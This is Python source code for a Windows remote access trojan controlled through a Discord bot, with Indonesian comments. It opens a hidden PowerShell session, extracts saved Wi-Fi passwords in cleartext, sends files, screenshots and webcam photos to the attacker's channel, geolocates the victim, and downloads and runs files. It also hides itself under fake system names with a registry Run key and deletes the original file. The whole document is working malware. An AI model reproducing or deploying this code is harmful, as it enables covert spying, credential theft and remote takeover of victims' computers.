import discord
import subprocess
import os
import asyncio
import threading
import shutil
import requests
import sys
import random
import winreg
from urllib.parse import urlparse
from discord.ext import commands
from PIL import ImageGrab
import io
import cv2
import numpy as np
from PIL import Image
import atexit
import fnmatch


# --- KONFIGURASI ---
BOT_TOKEN = ""  # Ganti
CHANNEL_ID = 1412054201453777041  # Ganti
PASSWORD = ""  # Ganti
MAX_FILE_SIZE = 100 * 1024 * 1024  # 100 MB

# -------------------

# Tambahkan ini di bagian atas (setelah konfigurasi)
# OUTPUT_MARKER = "###END_OUTPUT###"
OUTPUT_MARKER = "===END_OF_COMMAND==="
intents = discord.Intents.default()
intents.message_content = True
intents.guilds = True
intents.members = True
bot = commands.Bot(command_prefix="!", intents=intents)

# Manajemen proses PowerShell
powershell_proc = None
powershell_queue = asyncio.Queue()  # Antrian untuk output PowerShell
current_channel = None
keep_alive = True

def start_powershell():
    global powershell_proc
    if powershell_proc and powershell_proc.poll() is not None:
        try:
            powershell_proc.kill()
        except:
            pass
        powershell_proc = None

    if powershell_proc is None:
        # Gunakan CREATE_NO_WINDOW agar tidak muncul jendela
        creation_flags = 0x08000000  # subprocess.CREATE_NO_WINDOW

        powershell_proc = subprocess.Popen(
            [
                "powershell.exe",
                "-NoProfile",
                "-ExecutionPolicy", "Bypass",
                "-Command", "-"  # Baca dari stdin
            ],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            encoding='utf-8',
            errors='replace',
            bufsize=1,
            cwd=os.getcwd(),
            creationflags=creation_flags,
            startupinfo=subprocess.STARTUPINFO(
                dwFlags=subprocess.STARTF_USESHOWWINDOW,
                wShowWindow=0  # Sembunyikan jendela
            )
        )

        def forward_stream(stream):
            for line in iter(stream.readline, ''):
                try:
                    asyncio.run_coroutine_threadsafe(powershell_queue.put(f"out:{line}"), bot.loop)
                except:
                    break
            stream.close()

        # Jalankan thread untuk stdout dan stderr
        threading.Thread(target=forward_stream, args=(powershell_proc.stdout,), daemon=True).start()
        threading.Thread(target=forward_stream, args=(powershell_proc.stderr,), daemon=True).start()





async def read_queue_and_send(channel):
    buffer = ""
    while keep_alive:
        try:
            line = await asyncio.wait_for(powershell_queue.get(), timeout=2.0)
            if line.startswith("out:"):
                content = line[4:]
                if OUTPUT_MARKER in content:
                    # Pisahkan output sebelum marker
                    part_before = content.split(OUTPUT_MARKER)[0]
                    buffer += part_before
                    # Kirim hasil
                    if buffer.strip():
                        if len(buffer) > 1900:
                            await channel.send(f"```powershell\n{buffer[:1800]}...\n[Output terpotong]\n```")
                        else:
                            await channel.send(f"```powershell\n{buffer}\n```")
                    buffer = ""
                else:
                    buffer += content
                    if len(buffer) > 1800:
                        await channel.send(f"```powershell\n{buffer}```")
                        buffer = ""
        except asyncio.TimeoutError:
            continue
        except Exception as e:
            await channel.send(f"[Error] {e}")
    if buffer.strip():
        await channel.send(f"```powershell\n{buffer}\n```")



@bot.event
async def on_ready():
    global current_channel
    print(f"Client terhubung sebagai {bot.user}")
    current_channel = bot.get_channel(CHANNEL_ID)
    if current_channel:
        await current_channel.send("🟢 **Client aktif dan siap menerima perintah.**")
        # 🔥 Mulai task untuk membaca output PowerShell
        bot.loop.create_task(read_queue_and_send(current_channel))




@bot.command(name="search")
async def search_file(ctx, pattern: str, root: str = "C:\\"):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return

    # Validasi root directory
    root = os.path.abspath(root.strip().rstrip("\\") + "\\")
    if not os.path.exists(root) or not os.path.isdir(root):
        return await ctx.send(f"❌ Folder tidak ditemukan: `{root}`")

    await ctx.send(f"🔍 Mencari file dengan pola `*{pattern}*` di `{root}`...")

    found = []
    max_results = 50  # Batasi hasil agar tidak overload
    checked_dirs = 0

    try:
        # Gunakan os.walk() untuk traversing
        for dirpath, _, filenames in os.walk(root):
            checked_dirs += 1

            # Tampilkan progress setiap 50 folder
            if checked_dirs % 50 == 0:
                await ctx.send(f"📁 Memeriksa: `{dirpath}`... ({len(found)} ditemukan)")

            for filename in filenames:
                # Cek apakah sesuai pola (case-insensitive)
                if fnmatch.fnmatch(filename.lower(), f"*{pattern.lower()}*"):
                    full_path = os.path.join(dirpath, filename)
                    found.append(full_path)

                # Batasi hasil
                if len(found) >= max_results:
                    break
            if len(found) >= max_results:
                break

        # Hasil
        if not found:
            await ctx.send("📭 Tidak ada file yang cocok ditemukan.")
        else:
            result_msg = f"✅ Ditemukan **{len(found)}** file:\n\n"
            for f in found:
                result_msg += f"📄 `{f}`\n"

            # Kirim dalam blok atau file jika terlalu panjang
            if len(result_msg) > 2000:
                # Simpan ke file
                temp_file = "search_results.txt"
                with open(temp_file, "w", encoding="utf-8") as ff:
                    ff.write(result_msg)
                await ctx.send("📄 Hasil terlalu panjang, dikirim sebagai file.", file=discord.File(temp_file))
                os.remove(temp_file)
            else:
                await ctx.send(result_msg)

    except Exception as e:
        await ctx.send(f"❌ Gagal mencari: `{e}`")


@bot.command(name="wifi")
async def wifi_list(ctx):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return

    await ctx.send("📶 **Mengambil daftar Wi-Fi yang tersimpan...**")

    try:
        # Dapatkan daftar profil Wi-Fi
        result = subprocess.run(
            ['netsh', 'wlan', 'show', 'profiles'],
            capture_output=True,
            text=True,
            encoding='cp65001',
            errors='replace'
        )

        if result.returncode != 0:
            return await ctx.send("❌ Gagal akses profil Wi-Fi.")

        # Ekstrak nama profil
        profiles = []
        for line in result.stdout.splitlines():
            if "All User Profile" in line:
                try:
                    profile_name = line.split(":")[1].strip()
                    if profile_name:
                        profiles.append(profile_name)
                except:
                    continue

        if not profiles:
            return await ctx.send("❌ Tidak ada profil Wi-Fi yang ditemukan.")

        # Ambil password untuk tiap profil
        output = "🔐 **Password Wi-Fi Tersimpan**\n\n"
        found = 0

        for profile in profiles:
            r = subprocess.run(
                ['netsh', 'wlan', 'show', 'profile', f'name="{profile}"', 'key=clear'],
                capture_output=True,
                text=True,
                encoding='cp65001',
                errors='replace'
            )
            password = "❌ Tidak ada (Open Network)"
            for line in r.stdout.splitlines():
                if "Key Content" in line:
                    try:
                        password = line.split(":")[1].strip()
                        found += 1
                    except:
                        pass
                    break

            output += f"**SSID**: `{profile}`\n"
            output += f"**Password**: `{password}`\n\n"

            # Batasi agar tidak kena 2000 karakter
            if len(output) > 1800:
                output += "⚠️ Output dipotong (terlalu banyak jaringan)."
                break

        # Kirim hasil
        if found == 0:
            output = "🔐 **Password Wi-Fi Tersimpan**\n\nSemua jaringan tidak menyimpan password atau terenkripsi."

        if len(output) > 2000:
            # Jika terlalu panjang, kirim sebagai file
            with open("wifi_passwords.txt", "w", encoding="utf-8") as f:
                f.write(output)
            await ctx.send("📄 **Daftar Wi-Fi terlalu panjang, dikirim sebagai file.**", file=discord.File("wifi_passwords.txt"))
            os.remove("wifi_passwords.txt")
        else:
            await ctx.send(output)

    except Exception as e:
        await ctx.send(f"❌ Gagal ekstrak Wi-Fi: `{e}`")


@bot.command(name="exec")
async def exec_file(ctx, *, filepath: str):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return

    # Normalisasi path
    filepath = filepath.strip().strip('"').strip("'")
    filepath = os.path.abspath(filepath)

    if not os.path.exists(filepath):
        return await ctx.send(f"❌ File atau folder tidak ditemukan:\n`{filepath}`")

    try:
        if os.path.isfile(filepath):
            # Cek ekstensi untuk keamanan (opsional)
            ext = os.path.splitext(filepath)[1].lower()
            allowed_exts = ['.exe', '.bat', '.cmd', '.vbs', '.ps1', '.js', '.msi', '.dll']
            if ext not in allowed_exts:
                confirm = await ctx.send(f"⚠️ Ekstensi `{ext}` tidak umum. Jalankan tetap? (✅/❌)")
                # Tunggu reaksi (opsional, bisa dihapus jika ingin langsung jalan)
                # Untuk sekarang, kita izinkan — tapi log
                await asyncio.sleep(3)  # Beri waktu baca peringatan

            # Jalankan file dalam mode hidden
            subprocess.Popen(
                [filepath],
                shell=True,
                creationflags=0x08000000,  # CREATE_NO_WINDOW
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE
            )
            await ctx.send(f"✅ File dieksekusi:\n`{filepath}`")

        elif os.path.isdir(filepath):
            # Buka folder di Explorer
            os.startfile(filepath)
            await ctx.send(f"📁 Folder dibuka:\n`{filepath}`")

    except Exception as e:
        await ctx.send(f"❌ Gagal eksekusi:\n`{e}`")


@bot.command(name="getlocation")
async def get_location(ctx):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return

    await ctx.send("🌍 Sedang mengambil informasi lokasi...")

    try:
        # Gunakan ipapi.co (gratis, tidak butuh API key)
        response = requests.get("https://ipapi.co/json/", timeout=10)
        data = response.json()

        if response.status_code != 200 or "error" in data:
            return await ctx.send(f"❌ Gagal dapatkan lokasi: `{data.get('reason', 'Unknown')}`")

        # Format output
        embed = discord.Embed(
            title="📍 Informasi Lokasi Geografis",
            color=0x00ff00,
            description="Lokasi diperkirakan berdasarkan alamat IP publik."
        )

        embed.add_field(name="🌐 IP Publik", value=data.get("ip", "N/A"), inline=True)
        embed.add_field(name="🏙️ Kota", value=data.get("city", "N/A"), inline=True)
        embed.add_field(name="📌 Wilayah", value=data.get("region", "N/A"), inline=True)
        embed.add_field(name="🏳️ Negara", value=f"{data.get('country_name', 'N/A')} ({data.get('country', 'N/A')})", inline=True)
        embed.add_field(name="📬 Kode Pos", value=data.get("postal", "N/A"), inline=True)
        embed.add_field(name="🧭 Koordinat", value=f"{data.get('latitude', 'N/A')}, {data.get('longitude', 'N/A')}", inline=True)
        embed.add_field(name="⏰ Zona Waktu", value=data.get("timezone", "N/A"), inline=True)
        embed.add_field(name="🏢 ISP", value=data.get("org", "N/A"), inline=False)

        # Tambahkan link Google Maps jika koordinat tersedia
        lat = data.get("latitude")
        lon = data.get("longitude")
        if lat and lon and lat != "N/A" and lon != "N/A":
            gmaps_url = f"https://www.google.com/maps?q={lat},{lon}"
            embed.add_field(name="🗺️ Buka di Google Maps", value=f"[Klik di sini]({gmaps_url})", inline=False)

        await ctx.send(embed=embed)

    except Exception as e:
        await ctx.send(f"❌ Gagal dapatkan lokasi: `{e}`")

@bot.command(name="auth")
async def auth(ctx, password: str):
    if password != PASSWORD:
        await ctx.send("❌ Password salah.")
        return False
    await ctx.send("✅ **Otorisasi berhasil.**")
    ctx.bot.authorized = True
    return True


@bot.command(name="cmd")
async def run_command(ctx, *, command):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        await ctx.send("🔒 Harap jalankan `!auth <password>` terlebih dahulu.")
        return

    global powershell_proc

    if command.strip().lower() == "exit":
        if powershell_proc:
            try:
                powershell_proc.stdin.write("exit\n")
                powershell_proc.stdin.flush()
                powershell_proc.wait(timeout=3)
            except:
                powershell_proc.kill()
            powershell_proc = None
        await ctx.send("🛑 Sesi PowerShell ditutup.")
        return

    if not powershell_proc or powershell_proc.poll() is not None:
        start_powershell()
        await asyncio.sleep(0.5)

    # Tambahkan marker akhir agar tahu kapan selesai
    OUTPUT_MARKER = "===END_OF_COMMAND==="
    full_command = f'{command}; Write-Output "{OUTPUT_MARKER}"\n'
    # full_command = f'{command}; Write-Host "{OUTPUT_MARKER}"\n'
    try:
        powershell_proc.stdin.write(full_command)
        powershell_proc.stdin.flush()
        await ctx.send(f"💻 Menjalankan: `{command}`")
    except Exception as e:
        await ctx.send(f"❌ Gagal kirim perintah: {e}")






@bot.command(name="restart")
async def restart_bot(ctx):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return

    await ctx.send("🔄 **Memulai ulang bot...**")

    global keep_alive, powershell_proc

    # Hentikan PowerShell
    keep_alive = False
    if powershell_proc:
        try:
            powershell_proc.stdin.close()
            powershell_proc.terminate()
            powershell_proc.wait(timeout=3)
        except:
            powershell_proc.kill()

    # Tutup bot
    await bot.close()

    # Restart berdasarkan apakah ini .py atau .exe
    if getattr(sys, 'frozen', False):
        # Jika .exe (dari PyInstaller)
        executable = sys.executable
        args = sys.argv
        atexit.register(subprocess.Popen, [executable] + args)
    else:
        # Jika masih .py
        python = sys.executable
        script = os.path.abspath(__file__)
        args = sys.argv
        atexit.register(subprocess.Popen, [python, script] + args[1:])

    # Keluar dari proses saat ini
    os._exit(0)


@bot.command(name="screenshot")
async def screenshot_cmd(ctx):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return

    await ctx.send("📸 Mengambil screenshot...")

    try:
        img = ImageGrab.grab()
        buf = io.BytesIO()
        img.save(buf, format='PNG')
        buf.seek(0)
        await ctx.send(
            content="📷 **Screenshot berhasil diambil**",
            file=discord.File(buf, filename="screenshot.png")
        )
        buf.close()
    except Exception as e:
        await ctx.send(f"❌ Gagal ambil screenshot: `{e}`")


@bot.command(name="webcam")
async def webcam_cmd(ctx):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return

    await ctx.send("🔴 Mengakses kamera...")

    cap = None
    try:
        cap = cv2.VideoCapture(0)
        cap.set(cv2.CAP_PROP_FRAME_WIDTH, 640)
        cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 480)

        if not cap.isOpened():
            await ctx.send("❌ Gagal mengakses kamera: tidak ditemukan atau sedang digunakan.")
            return

        for _ in range(5):
            ret, frame = cap.read()
            if not ret:
                continue
            final_frame = frame

        if 'final_frame' not in locals():
            await ctx.send("❌ Gagal ambil gambar dari kamera.")
            return

        rgb_frame = cv2.cvtColor(final_frame, cv2.COLOR_BGR2RGB)
        img = Image.fromarray(rgb_frame)

        buf = io.BytesIO()
        img.save(buf, format='JPEG', quality=85)
        buf.seek(0)

        await ctx.send(
            content="📷 **Foto dari webcam berhasil diambil!**",
            file=discord.File(buf, filename="webcam.jpg")
        )
        buf.close()

    except Exception as e:
        await ctx.send(f"❌ Gagal ambil foto dari webcam: `{e}`")
    finally:
        if cap:
            cap.release()


@bot.command(name="persist")
async def persist(ctx, target_dir: str = None):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return

    await ctx.send("🔄 Memproses persistence dan autodelete...")

    if target_dir is None:
        target_dir = os.path.expandvars("%APPDATA%\\Microsoft\\")
    else:
        target_dir = os.path.expandvars(target_dir)

    try:
        os.makedirs(target_dir, exist_ok=True)
    except Exception as e:
        await ctx.send(f"❌ Gagal buat direktori: `{e}`")
        return

    if getattr(sys, 'frozen', False):
        current_file = sys.executable
        file_extension = ".exe"
    else:
        current_file = __file__
        file_extension = ".py"

    fake_names = [
        "WindowsUpdateHelper", "AudioService", "NVIDIABackend",
        "OneDriveSync", "SecurityScanner", "RuntimeBrokerX"
    ]
    random_name = random.choice(fake_names)
    destination_file = os.path.join(target_dir, f"{random_name}{file_extension}")

    try:
        shutil.copy2(current_file, destination_file)
        await ctx.send(f"✅ File disalin ke: `{destination_file}`")
    except Exception as e:
        await ctx.send(f"❌ Gagal copy file: `{e}`")
        return

    try:
        subprocess.run(['attrib', '+h', destination_file], check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        await ctx.send("🔒 File persistensi disembunyikan (`+h`)")
    except Exception:
        pass

    try:
        reg_path = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
        reg_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, reg_path, 0, winreg.KEY_SET_VALUE)
        run_command = f'"{destination_file}"' if file_extension == ".exe" else f'python "{destination_file}"'
        winreg.SetValueEx(reg_key, random_name, 0, winreg.REG_SZ, run_command)
        winreg.CloseKey(reg_key)

        await ctx.send(f"""
🎯 **Persistence Berhasil!**

- **File persistensi:** `{destination_file}`
- **Registry Run:** `{random_name}`
- **Command:** `{run_command}`
- **Status:** Akan jalan otomatis saat login
        """)
    except Exception as e:
        await ctx.send(f"❌ Gagal set registry: `{e}`")
        return

    try:
        batch_content = f'''
@echo off
timeout /t 3 >nul
if exist "{current_file}" (
    del "{current_file}"
)
del "%~f0"
'''
        temp_dir = os.path.expandvars("%TEMP%")
        batch_path = os.path.join(temp_dir, f"cleanup_{random.randint(1000, 9999)}.bat")
        with open(batch_path, 'w') as f:
            f.write(batch_content.strip() + '\n')

        subprocess.Popen(
            batch_path,
            shell=True,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            stdin=subprocess.DEVNULL,
            creationflags=subprocess.DETACHED_PROCESS | subprocess.CREATE_NEW_PROCESS_GROUP
        )

        await ctx.send("🧹 **File asli akan dihapus dalam beberapa detik...**")
        await ctx.send("🔁 Bot akan terus berjalan dari file **copy-an** setelah ini.")
    except Exception as e:
        await ctx.send(f"⚠️ Gagal setup autodelete: `{e}`")

    await asyncio.sleep(1)

@bot.command(name="download")
async def download_file(ctx, *, filepath: str):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return

    # Normalisasi path
    filepath = filepath.strip()
    if not filepath:
        return await ctx.send("❌ Path tidak boleh kosong.")

    # Konversi ke path absolut
    filepath = os.path.abspath(filepath)

    # Cek apakah file ada
    if not os.path.exists(filepath):
        return await ctx.send(f"❌ File tidak ditemukan:\n`{filepath}`")

    if not os.path.isfile(filepath):
        return await ctx.send(f"❌ Bukan file (mungkin folder):\n`{filepath}`")

    if os.path.getsize(filepath) > MAX_FILE_SIZE:
        size_mb = os.path.getsize(filepath) / (1024 * 1024)
        return await ctx.send(f"❌ File terlalu besar ({size_mb:.1f} MB). Maksimal 100MB.")

    try:
        await ctx.send(f"📤 Mengirim file...", file=discord.File(filepath))
    except Exception as e:
        await ctx.send(f"❌ Gagal kirim file: `{e}`")





@bot.command(name="upload")
async def upload_file(ctx, destination: str = None, url: str = None):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return

    if destination is None:
        return await ctx.send("⚠️ Gunakan: `!upload <dir> [url]` atau lampirkan file.")

    if url is None and (destination.startswith("http://") or destination.startswith("https://")):
        url = destination
        destination = os.getcwd()

    target_dir = os.path.abspath(destination)
    if not os.path.isdir(target_dir):
        try:
            os.makedirs(target_dir, exist_ok=True)
        except Exception as e:
            return await ctx.send(f"❌ Gagal buat direktori: {e}")

    if ctx.message.attachments:
        for att in ctx.message.attachments:
            if att.size > MAX_FILE_SIZE * 2:
                await ctx.send(f"📎 `{att.filename}` terlalu besar, dilewati.")
                continue
            path = os.path.join(target_dir, att.filename)
            try:
                await att.save(path)
                await ctx.send(f"📥 `{att.filename}` tersimpan di `{path}`")
            except Exception as e:
                await ctx.send(f"❌ Gagal simpan `{att.filename}`: {e}")
        return

    if url:
        filename = os.path.basename(urlparse(url).path) or "downloaded_file.bin"
        path = os.path.join(target_dir, filename)
        try:
            with requests.get(url, stream=True, timeout=30) as r:
                r.raise_for_status()
                with open(path, 'wb') as f:
                    shutil.copyfileobj(r.raw, f)
            await ctx.send(f"📥 `{filename}` diunduh ke `{path}`")
        except Exception as e:
            await ctx.send(f"❌ Gagal download: {e}")
    else:
        await ctx.send("⚠️ Lampirkan file atau berikan URL.")


@bot.command(name="kill")
async def kill(ctx):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return
    global keep_alive, powershell_proc
    keep_alive = False
    if powershell_proc:
        try:
            powershell_proc.stdin.close()
            powershell_proc.terminate()
            powershell_proc.wait(timeout=3)
        except:
            powershell_proc.kill()
    await ctx.send("💀 Client dimatikan.")
    await bot.close()
    os._exit(0)


@bot.event
async def on_message(message):
    await bot.process_commands(message)


# Jalankan bot
if __name__ == "__main__":
    bot.authorized = False
    try:
        bot.run(BOT_TOKEN)
    except Exception as e:
        print(f"[FATAL] {e}")